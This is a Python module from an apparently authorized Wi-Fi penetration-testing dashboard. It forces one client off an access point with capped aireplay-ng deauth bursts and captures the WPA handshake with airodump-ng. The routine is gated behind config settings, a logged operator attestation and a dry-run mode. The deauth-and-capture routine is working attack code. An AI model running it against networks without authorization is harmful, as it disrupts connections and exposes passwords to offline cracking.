"""Authorized engagement: force one client on one access point to reconnect,
and capture the WPA handshake. For networks you own or are contracted to test.

This is the only part of the dashboard that transmits. It is built to be used
deliberately and on authorized targets only:

  * It does nothing unless [engage] enabled = true is set in config.ini.
  * The operator names themselves and a written authorization reference, and
    that attestation is appended to engagements.log BEFORE any frame is sent.
    If the log can't be written, the run is refused.
  * One pinned target: a BSSID, its channel, and one client MAC. No broadcast
    / "everyone on the air" mode.
  * The deauth is bounded -- a small, capped number of frames to nudge a
    reconnect, then it stops. There is no continuous flood.
  * Dry run prints the exact commands and transmits nothing.

It shells out to the aircrack-ng suite (airodump-ng, aireplay-ng, aircrack-ng)
and iw, which need root; set [engage] sudo = true to prefix sudo -n.
"""

import json
import os
import re
import shutil
import signal
import subprocess
import threading
import time

MAC_RE = re.compile(r"^[0-9A-Fa-f]{2}(:[0-9A-Fa-f]{2}){5}$")
CHAN_RE = re.compile(r"^[0-9]{1,3}$")
NAME_RE = re.compile(r"^[A-Za-z0-9_.-]{1,16}$")

# Hard safety caps on how much is ever transmitted, regardless of the request.
MAX_ROUNDS = 10          # bursts of deauth
MAX_BURST = 10           # frames per burst (aireplay --deauth <n> sends 2n frames)
DEFAULT_ROUNDS = 5
DEFAULT_BURST = 5
ROUND_GAP = 4            # seconds between bursts, so clients can reconnect
CAPTURE_LINGER = 45      # seconds to keep listening for the handshake after the last burst

TOOLS = ("airodump-ng", "aireplay-ng", "aircrack-ng", "iw")


def valid_mac(mac):
    return bool(MAC_RE.match(mac or ""))


def tools_present():
    return [t for t in TOOLS if not shutil.which(t)]


class Engagement:
    """A single run. One at a time; start() refuses while another is active."""

    def __init__(self, out_dir, log_path, sudo=False, dry_run=False):
        self.out_dir = out_dir
        self.log_path = log_path
        self.sudo = sudo
        self._forced_dry = dry_run   # config can force every run to be a dry run
        self._lock = threading.Lock()
        self._reset()

    def _reset(self):
        self.active = False
        self.stopping = False
        self.dry_run = self._forced_dry
        self.state = "idle"       # idle|preparing|capturing|handshake|stopped|error
        self.error = ""
        self.target = {}
        self.adapter = ""
        self.mon = ""
        self.cap_prefix = ""
        self.handshake = False
        self.started = 0
        self.rounds_done = 0
        self.frames_sent = 0
        self.log_lines = []
        self._procs = []
        self._thread = None

    # -- logging ------------------------------------------------------------
    def _audit(self, action, **extra):
        rec = {"ts": time.strftime("%Y-%m-%dT%H:%M:%S%z"), "action": action,
               "operator": self.target.get("operator", ""), "scope": self.target.get("scope", ""),
               "bssid": self.target.get("bssid", ""), "ssid": self.target.get("ssid", ""),
               "channel": self.target.get("channel", ""), "client": self.target.get("client", ""),
               "adapter": self.adapter, "dry_run": self.dry_run, **extra}
        line = json.dumps(rec)
        # The authorization record must reach disk before anything transmits.
        with open(self.log_path, "a", encoding="utf-8") as fh:
            fh.write(line + "\n")
            fh.flush()
            os.fsync(fh.fileno())

    def _note(self, text):
        self.log_lines.append(f"{time.strftime('%H:%M:%S')}  {text}")
        self.log_lines = self.log_lines[-200:]

    # -- shell --------------------------------------------------------------
    def _argv(self, args):
        return (["sudo", "-n"] + args) if self.sudo and os.geteuid() != 0 else args

    def _run(self, args, timeout=30):
        argv = self._argv(args)
        if self.dry_run:
            self._note("(dry run) " + " ".join(argv))
            return 0, "", ""
        try:
            p = subprocess.run(argv, capture_output=True, text=True, timeout=timeout)
        except subprocess.TimeoutExpired:
            self._note("timed out: " + " ".join(argv))
            return 124, "", "timeout"
        except FileNotFoundError:
            raise RuntimeError(f"{args[0]} is not installed")
        return p.returncode, p.stdout, p.stderr

    def _popen(self, args):
        argv = self._argv(args)
        self._note("start: " + " ".join(argv))
        if self.dry_run:
            return None
        p = subprocess.Popen(argv, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                             start_new_session=True)
        self._procs.append(p)
        return p

    # -- lifecycle ----------------------------------------------------------
    def start(self, params, adapter_check):
        """Validate, log the authorization, and begin. Returns (ok, message).

        adapter_check(name) -> (ok, monitor_iface_or_reason): the server passes
        this so the engagement never grabs an adapter Kismet is using or the
        built-in card.
        """
        with self._lock:
            if self.active:
                return False, "An engagement is already running."
            bssid = (params.get("bssid") or "").upper().strip()
            client = (params.get("client") or "").upper().strip()
            channel = str(params.get("channel") or "").strip()
            operator = (params.get("operator") or "").strip()
            scope = (params.get("scope") or "").strip()
            adapter = (params.get("adapter") or "").strip()
            ssid = (params.get("ssid") or "").strip()[:64]
            if not valid_mac(bssid):
                return False, "Enter a valid target BSSID."
            if not valid_mac(client):
                return False, "Enter the client MAC to reconnect (the device you're testing)."
            if client == bssid:
                return False, "The client MAC can't be the access point's own BSSID."
            if not CHAN_RE.match(channel):
                return False, "Enter the target's channel as a number."
            if len(operator) < 2 or not NAME_RE.match(operator.replace(" ", "")):
                return False, "Enter the operator name (who is running this test)."
            if len(scope) < 8:
                return False, "Enter the authorization reference: whose network this is and what permits the test."
            if not params.get("authorized"):
                return False, "Confirm you are authorized to test this target."
            if not NAME_RE.match(adapter):
                return False, "Choose a capture adapter."
            ok, mon = adapter_check(adapter)
            if not ok:
                return False, mon  # reason

            rounds = max(1, min(MAX_ROUNDS, int(params.get("rounds") or DEFAULT_ROUNDS)))
            burst = max(1, min(MAX_BURST, int(params.get("burst") or DEFAULT_BURST)))

            self._reset()
            self.active = True
            self.dry_run = self._forced_dry or bool(params.get("dry_run"))
            self.state = "preparing"
            self.adapter = adapter
            self.mon = mon
            self.rounds, self.burst = rounds, burst
            self.target = {"bssid": bssid, "client": client, "channel": channel, "ssid": ssid,
                           "operator": operator, "scope": scope}
            self.started = int(time.time())
            folder = os.path.join(self.out_dir, f"{self.started}-{bssid.replace(':', '')}")
            os.makedirs(folder, exist_ok=True)
            self.cap_prefix = os.path.join(folder, "capture")
            try:
                self._audit("authorized", rounds=rounds, burst=burst, mon=mon)
            except OSError as e:
                self._reset()
                return False, f"Couldn't write the authorization log, so nothing was sent ({e.__class__.__name__})."
            self._note(f"authorized by {operator} -- {scope}")
            self._thread = threading.Thread(target=self._worker, daemon=True)
            self._thread.start()
            return True, ("Dry run started." if self.dry_run else "Engagement started.")

    def _worker(self):
        t = self.target
        try:
            self._note(f"putting {self.mon} into monitor mode on channel {t['channel']}")
            # Ensure the chosen interface is a monitor on the target's channel.
            self._run(["ip", "link", "set", self.mon, "down"])
            self._run(["iw", "dev", self.mon, "set", "type", "monitor"])
            self._run(["ip", "link", "set", self.mon, "up"])
            self._run(["iw", "dev", self.mon, "set", "channel", t["channel"]])
            self.state = "capturing"
            self._popen(["airodump-ng", "-c", t["channel"], "--bssid", t["bssid"],
                         "-w", self.cap_prefix, "--output-format", "pcap,csv", self.mon])
            time.sleep(2)
            for i in range(self.rounds):
                if self.stopping:
                    break
                self.rounds_done = i + 1
                self._note(f"deauth burst {i + 1}/{self.rounds} -> client {t['client']}")
                self._run(["aireplay-ng", "--deauth", str(self.burst),
                           "-a", t["bssid"], "-c", t["client"], self.mon], timeout=20)
                self.frames_sent += self.burst * 2
                self._check_handshake()
                if self.handshake:
                    break
                time.sleep(ROUND_GAP)
            end = time.time() + CAPTURE_LINGER
            while not self.stopping and not self.handshake and time.time() < end:
                self._check_handshake()
                time.sleep(3)
            self.state = "handshake" if self.handshake else ("stopped" if self.stopping else "stopped")
            self._audit("handshake" if self.handshake else "ended",
                        frames_sent=self.frames_sent, got_handshake=self.handshake)
            self._note("handshake captured" if self.handshake else "finished, no handshake")
        except RuntimeError as e:
            self.state, self.error = "error", str(e)
            self._note("error: " + str(e))
            try:
                self._audit("error", detail=str(e))
            except OSError:
                pass
        except Exception as e:  # keep the adapter teardown guaranteed
            self.state, self.error = "error", f"{e.__class__.__name__}"
            self._note("error: " + repr(e))
        finally:
            self._teardown()
            self.active = False

    def _check_handshake(self):
        cap = self.cap_prefix + "-01.cap"
        if self.dry_run:
            # Simulate a capture partway through so the UI flow can be tested.
            if self.rounds_done >= min(2, self.rounds):
                self.handshake = True
            return
        if not os.path.exists(cap):
            return
        code, out, _ = self._run(["aircrack-ng", cap], timeout=30)
        if re.search(r"\(\s*[1-9]\d*\s+handshake", out) or "WPA (1 handshake)" in out:
            self.handshake = True

    def _teardown(self):
        for p in self._procs:
            if p and p.poll() is None:
                try:
                    os.killpg(os.getpgid(p.pid), signal.SIGTERM)
                except (ProcessLookupError, PermissionError):
                    try:
                        p.terminate()
                    except Exception:
                        pass
        self._procs = []
        self._note("capture stopped")

    def stop(self):
        if not self.active:
            return False, "No engagement is running."
        self.stopping = True
        self._note("stop requested")
        return True, "Stopping."

    def status(self):
        return {
            "enabled": True, "active": self.active, "state": self.state, "error": self.error,
            "dry_run": self.dry_run, "target": self.target, "adapter": self.adapter,
            "handshake": self.handshake, "frames_sent": self.frames_sent,
            "rounds": getattr(self, "rounds", 0), "rounds_done": self.rounds_done,
            "capture": (self.cap_prefix + "-01.cap") if self.cap_prefix and self.handshake else "",
            "started": self.started, "log": self.log_lines[-40:],
        }
